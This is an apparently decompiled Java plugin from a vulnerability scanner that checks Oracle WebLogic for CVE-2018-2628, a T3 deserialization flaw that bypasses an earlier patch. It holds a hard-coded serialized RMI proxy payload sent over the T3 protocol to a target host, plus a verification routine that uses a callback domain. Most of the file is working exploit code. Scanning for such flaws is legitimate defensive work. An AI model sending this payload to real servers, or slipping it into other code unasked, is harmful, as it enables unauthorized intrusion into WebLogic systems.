/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2018_2628 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2018-2628)";
    private String descript = "CVE-2017-3248 \u8865\u4e01\u7ed5\u8fc7\uff0c\u8865\u4e01\u4e2dInboundMsgAbbrev\u7684resolveProxyClass\u5904\u7406rmi\u63a5\u53e3\u7c7b\u578b\uff0c\u53ea\u5224\u65ad\u4e86java.rmi.registry.Registry\u3002";
    private String code = "CVE-2017-3248";

    public String Check(String string) throws Exception {
        String string2 = "aced0005737d00000001001d6a6176612e726d692e61637469766174696f6e2e416374697661746f72787200176a6176612e6c616e672e7265666c6563742e50726f7879e127da20cc1043cb0200014c0001687400254c6a6176612f6c616e672f7265666c6563742f496e766f636174696f6e48616e646c65723b78707372002d6a6176612e726d692e7365727665722e52656d6f74654f626a656374496e766f636174696f6e48616e646c657200000000000000020200007872001c6a6176612e726d692e7365727665722e52656d6f74654f626a656374d361b4910c61331e03000078707729000a556e69636173745265660000000005a2000000005649e3fd00000000000000000000000000000078";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.3.0", "12.2.1.2", "12.2.1.3"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2018_2628 cVE_2018_2628 = new CVE_2018_2628();
        String string = cVE_2018_2628.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
